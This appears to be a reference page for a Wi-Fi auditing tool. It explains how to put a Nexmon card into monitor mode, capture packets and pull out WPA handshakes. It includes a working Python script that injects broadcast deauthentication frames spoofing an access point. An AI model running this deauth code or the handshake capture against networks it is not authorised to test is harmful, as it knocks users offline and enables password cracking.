# Nexmon reference

A cheat-sheet for driving the Nexmon card by hand — useful for debugging, scripting, or understanding what nexhunt does under the hood. Everything here is what nexhunt automates.

> Run these **as root, inside the Kali chroot**, with `nexutil` reachable (usually `/system/xbin/nexutil`).

## nexutil essentials

| Command | Does |
|---|---|
| `nexutil -V` | Print platform + firmware version (sanity check the card). |
| `nexutil -m2` | Enable monitor mode **with radiotap headers** (what you want). |
| `nexutil -m1` | Enable monitor mode without radiotap headers. |
| `nexutil -m0` | Disable monitor mode (back to normal/managed). |
| `nexutil -m` | **Read** current monitor state (`monitor: 0/1/2`). |
| `nexutil -k` | **Read** current channel (`chanspec`). |
| `nexutil -s0x1001 -v0x<chanspec>` | **Set** channel via chanspec (see below). |

`__nex_driver_io: error` in the output is harmless noise on this card — ignore it as long as the state reads back correctly.

## The golden rules

These are non-obvious and cost real debugging time:

1. **Set the channel *before* enabling monitor mode.**
2. **Never bring the interface down/up (`ip link set wlan0 down/up`) while in monitor mode** — it throws `__nex_driver_io: error` and resets monitor to 0.
3. **The interface reports link type `EN10MB`, not radiotap.** Captures must be re-tagged with `editcap -T ieee-802-11-radiotap` before `tshark`/Wireshark read them correctly.
4. **`tcpdump` needs `-Z root`** in a fresh chroot (there's no `tcpdump` user to drop privileges to).
5. **`nexutil -m2`**, not `nexutil -m true`. The `true/false` form errors with "Too many arguments."

## Channel ↔ chanspec

For 2.4 GHz, 20 MHz channels, the chanspec is simply `0x1000 + channel`:

| Channel | chanspec |
|---|---|
| 1 | `0x1001` |
| 2 | `0x1002` |
| 6 | `0x1006` |
| 11 | `0x100b` |

Set channel 6:

```bash
nexutil -s0x1001 -v0x1006
```

(The `-s0x1001` selects the "set chanspec" ioctl; `-v` is the value. nexhunt does this in `set_channel()`.)

> 5 GHz chanspecs use a different encoding and aren't covered here — nexhunt is 2.4 GHz only for now.

## Manual capture (what `wifimon`/nexhunt scan does)

```bash
# 1. enable monitor on channel 6
nexutil -m2
nexutil -s0x1001 -v0x1006

# 2. capture 8 seconds to a pcap
timeout 8 tcpdump -i wlan0 -Z root -w /tmp/cap.pcap

# 3. re-tag as radiotap so decoders understand it
editcap -T ieee-802-11-radiotap /tmp/cap.pcap /tmp/cap_rt.pcap

# 4. list access points (beacons) with SSID + channel
tshark -r /tmp/cap_rt.pcap -Y 'wlan.fc.type_subtype==0x0008' \
  -T fields -e wlan.bssid -e wlan.ssid -e wlan.ds.current_channel

# 5. list EAPOL handshake messages (to check a capture)
tshark -r /tmp/cap_rt.pcap -Y 'eapol' \
  -T fields -e wlan.bssid -e wlan_rsna_eapol.keydes.msgnr
```

A crackable WPA handshake needs message **2** plus an ANonce from message **1 or 3**.

## Manual injection (deauth)

Standard `aireplay-ng`/`mdk3` **won't** inject on this card (they fail at `SIOCSIWMODE`). Injection works via a raw socket. Minimal Python, broadcast-deauth spoofing an AP (`AP` = its BSSID):

```python
import socket, struct
AP = bytes.fromhex("946A7749D565")            # the AP's BSSID
BCAST = b"\xff\xff\xff\xff\xff\xff"
radiotap = struct.pack("<BBHI", 0, 0, 8, 0)
frame = radiotap + b"\xc0\x00" + b"\x00\x00" + BCAST + AP + AP + b"\x00\x00" + b"\x07\x00"
s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, 0)
s.bind(("wlan0", 0))
for _ in range(64):
    s.send(frame)
s.close()
```

(Monitor mode must be on and the channel set to the AP's channel first.) This is exactly what nexhunt's `deauth()` does.

## Restore Wi-Fi

From the **chroot** (slow, ~1–2 min — the best available there):

```bash
nexutil -m0
setprop ctl.restart p2p_supplicant   # supplicant service name may differ on other devices
```

From an **Android** shell (fast, ~seconds — `svc` doesn't work in the chroot):

```bash
nexutil -m0
svc wifi disable; svc wifi enable
```

## Related

- [How it works](how-it-works.md) — why the raw-socket approach is necessary.
- [Troubleshooting](troubleshooting.md) — when the above misbehaves.
